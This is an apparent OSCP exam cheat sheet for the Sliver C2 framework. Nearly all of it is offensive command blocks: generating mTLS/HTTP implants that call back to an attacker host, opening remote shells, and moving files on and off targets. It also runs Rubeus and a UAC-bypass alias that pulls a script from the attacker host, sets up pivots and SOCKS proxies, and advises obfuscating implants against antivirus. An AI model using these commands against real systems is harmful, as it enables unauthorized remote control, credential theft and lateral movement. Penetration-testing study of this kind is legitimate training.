---
title: Sliver C2
description: Sliver implants, sessions, shells, file transfer, and pivoting for the
  exam.
tags:
  - oscp
  - c2
  - sliver
  - post-exploitation
  - pivoting
  - reference
---

# Sliver C2

> [!note] Verify against your installed version — flags shift between Sliver releases. Built from standard Sliver usage; confirm before relying on it in the exam.

## Trigger / when to use

You want a stabler callback than a raw netcat shell — background sessions, built-in file transfer, and pivoting — without Metasploit/Meterpreter (which the exam restricts). Sliver is a single static server + implant.

## Start the server and generate an implant

```bash
sliver-server                                           # start the server console
# inside the sliver console:
generate --mtls <LHOST>:443 --os windows --arch amd64 --save /tmp/   # mTLS implant (recommended)
generate --http <LHOST> --os linux --arch amd64 --save /tmp/         # HTTP(S) implant
generate beacon --mtls <LHOST>:443 --os windows --save /tmp/         # low-and-slow beacon
```

Deliver the implant with any [[OSCP/Reference/Access-and-Transfers|file transfer]], then start a listener:

```bash
mtls --lport 443           # listen for mTLS implants
http                       # HTTP listener
https                      # HTTPS listener
```

## Sessions and shells

```bash
sessions                   # list active sessions
use <SESSION_ID>           # interact with a session
info                       # host / user / privilege details
shell                      # drop to an interactive OS shell
execute -o <CMD> <ARGS>    # run a single command, capture output
background                 # return to the server console
```

## File transfer

```bash
upload /local/path C:\\Windows\\Temp\\file.exe     # push a file to the target
download C:\\Users\\<USER>\\flag.txt ./            # pull a file back
```

## Post-exploitation (assemblies and extensions)

```bash
armory install all                                  # install the community extensions/aliases bundle (do once)
armory install <NAME>                               # install a single extension/alias (e.g. sharpsh, rubeus)
execute-assembly /path/Rubeus.exe triage            # run a .NET assembly in memory (needs the process it spawns)
sideload /path/tool.dll                             # load and run an unmanaged DLL/shared object in memory
sharpsh -- -u http://<LHOST>/b.ps1 -c Bypass-UAC    # alias example; args after -- are passed to the alias
```

Aliases wrap `sideload`/`execute-assembly`; bundles group extensions so `armory install` pulls them in one step. Pass tool arguments after `--` so Sliver forwards them instead of parsing them.

## Pivoting

```bash
pivots tcp --bind <PORT>                            # start a TCP pivot listener on the implant
generate --tcp-pivot <PIVOT_HOST>:<PORT> --os windows --save /tmp/   # child implant that routes via the pivot
socks5 start                                        # SOCKS5 proxy through the session (pair with proxychains)
portfwd add --bind <LPORT> --remote <TARGET_IP>:<RPORT>   # forward a single port
```

Pair `socks5 start` with `proxychains` — see the [[OSCP/Reference/Pivoting|pivoting reference]].

## Common pitfalls

- **Implant won't call back** — listener protocol must match the implant (`--mtls` implant needs `mtls` listener). Check `<LHOST>` is reachable and the port is open.
- **AV eats the implant** — generate with a beacon + HTTPS, or obfuscate; on the exam, prefer getting onto a writable path first.
- **Lost the console** — the server keeps sessions alive; reconnect with `sliver-client` / `sliver-server` and run `sessions`.

## See also

- [[OSCP/Reference/Shells|Shells reference]] · [[OSCP/Reference/Pivoting|Pivoting reference]] · [[OSCP/Reference/Access-and-Transfers|Access & transfers]]
